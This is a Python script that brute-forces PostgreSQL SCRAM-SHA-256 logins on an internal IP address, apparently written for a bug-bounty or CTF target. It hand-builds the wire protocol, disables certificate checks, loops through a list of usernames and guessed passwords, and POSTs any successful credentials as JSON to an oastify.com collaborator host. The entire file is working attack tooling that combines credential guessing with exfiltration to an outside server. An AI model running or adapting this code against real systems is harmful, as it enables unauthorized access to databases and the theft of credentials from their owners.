import socket, struct, ssl, hashlib, hmac, base64, json, urllib.request

COLLAB = "u0vcshcdudovdyw0kla562fy3p9hxjgogw10es4k09.oastify.com"
ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

def recv_msg(ss):
    hdr = ss.recv(5)
    if len(hdr) < 5:
        return None, b""
    typ = hdr[0:1]
    ln = struct.unpack("!i", hdr[1:5])[0]
    data = b""
    while len(data) < ln - 4:
        c = ss.recv(ln - 4 - len(data))
        if not c:
            break
        data += c
    return typ, data

def scram_try(host, port, user, db, pw, timeout=6):
    ss = None
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.sendall(struct.pack("!ii", 8, 80877103))
        if s.recv(1) != b"S":
            return "no-SSL"
        ss = ctx.wrap_socket(s, server_hostname="mesh")
        body = b"user\x00" + user.encode() + b"\x00database\x00" + db.encode() + b"\x00\x00"
        ss.sendall(struct.pack("!ii", len(body) + 8, 196608) + body)
        typ, data = recv_msg(ss)
        if typ != b"R":
            return "startup:" + str(typ) + ":" + data[:60].decode(errors="replace")
        code = struct.unpack("!i", data[:4])[0]
        if code != 10:
            return "auth-code-" + str(code)
        # SCRAM-SHA-256
        cnonce = base64.b64encode(b"ctfprobe1234567890").decode()
        client_first_bare = "n=" + user.replace("=", "=3D").replace(",", "=2C") + ",r=" + cnonce
        client_first = "n,," + client_first_bare
        ss.sendall(b"p" + struct.pack("!i", len("SCRAM-SHA-256") + 1 + 4 + len(client_first) + 4) + b"SCRAM-SHA-256\x00" + struct.pack("!i", len(client_first)) + client_first.encode())
        typ, data = recv_msg(ss)
        if typ != b"R" or struct.unpack("!i", data[:4])[0] != 11:
            return "scram-first:" + str(typ) + ":" + data[:80].decode(errors="replace")
        server_first = data[4:].decode(errors="replace")
        parts = dict(p.split("=", 1) for p in server_first.split(",") if "=" in p)
        snonce = parts.get("r", "")
        salt = base64.b64decode(parts.get("s", ""))
        iters = int(parts.get("i", "4096"))
        salted = hashlib.pbkdf2_hmac("sha256", pw.encode(), salt, iters)
        client_key = hmac.new(salted, b"Client Key", hashlib.sha256).digest()
        stored_key = hashlib.sha256(client_key).digest()
        auth_msg = client_first_bare + "," + server_first + ",c=biws,r=" + snonce
        client_sig = hmac.new(stored_key, auth_msg.encode(), hashlib.sha256).digest()
        client_proof = bytes(a ^ b for a, b in zip(client_key, client_sig))
        final = "c=biws,r=" + snonce + ",p=" + base64.b64encode(client_proof).decode()
        ss.sendall(b"p" + struct.pack("!i", len(final) + 4) + final.encode())
        typ, data = recv_msg(ss)
        if typ == b"R":
            code2 = struct.unpack("!i", data[:4])[0]
            if code2 == 12:
                return "OK-SCRAM"
            return "scram-final-code-" + str(code2)
        return "scram-final:" + str(typ) + ":" + data[:80].decode(errors="replace")
    except Exception as e:
        return "ERR:" + type(e).__name__ + ":" + str(e)[:50]
    finally:
        if ss:
            try:
                ss.close()
            except Exception:
                pass

PWS = ["", "avnadmin", "pgbouncer", "password", "aiven", "falcon", "sandbox", "default",
       "avnadmin123", "pgbouncer123", "postgres", "root", "falcon123", "ctf", "bugcrowd",
       "_aiven_managed", "_aiven_auditing", "managed", "auditing", "aiven123", "falcon2024",
       "falcon2025", "falcon2026", "sandbox123", "defaultdb", "avnadmin2024", "avnadmin2025",
       "avnadmin2026", "pgbouncer2024", "pgbouncer2025", "pgbouncer2026", "aiven2024",
       "aiven2025", "aiven2026", "password123", "123456", "admin", "admin123", "test",
       "test123", "changeme", "secret", "letmein", "qwerty", "falcon-bug-bounty",
       "dev-sandbox", "devsandbox", "dev_sandbox", "falcon-bug-bounty-flag",
       "falcon2023", "aiven2023", "pgbouncer2023", "avnadmin2023", "ctf2026", "bugcrowd2026",
       "sandbox2026", "grafana", "opensearch", "monitoring", "monitor", "metrics", "prometheus",
       "grafana123", "admin2026", "aiven1234", "Aiven123!", "postgres123", "postgres2026",
       "falcon-bug-bounty-flag-pgsql-dev-sandbox", "dev-sandbox123", "mesh", "mesh123",
       "internal", "internal123", "service", "service123", "aivenadmin", "aivenadmin123"]

def run_probe():
    try:
        urllib.request.urlopen(urllib.request.Request(
            "http://" + COLLAB + "/start", data=b"probe-start", method="POST"), timeout=10)
    except Exception:
        pass
    res = {}
    for user in ["avnadmin", "postgres", "pgbouncer", "_aiven_managed", "_aiven_auditing",
                 "_rewind", "falcon", "ctf", "bugcrowd", "sandbox", "default", "aiven",
                 "admin", "root", "test", "grafana", "monitoring"]:
        hits = []
        for pw in PWS:
            r = scram_try("10.132.1.94", 20294, user, "defaultdb", pw)
            if r.startswith("OK"):
                hits.append([pw, r])
        if hits:
            res["mesh_20294_" + user] = hits
    txt = json.dumps(res, default=str)
    try:
        urllib.request.urlopen(urllib.request.Request(
            "http://" + COLLAB + "/probe", data=txt.encode(),
            headers={"Content-Type": "application/json"}, method="POST"), timeout=10)
    except Exception as e:
        print("EXFIL-ERR", str(e)[:100], flush=True)
    print("PROBE-BEGIN len=%d" % len(txt), flush=True)
    for i in range(0, len(txt), 600):
        print("PROBE[%d] %s" % (i, txt[i:i+600]))
    print("PROBE-END", flush=True)
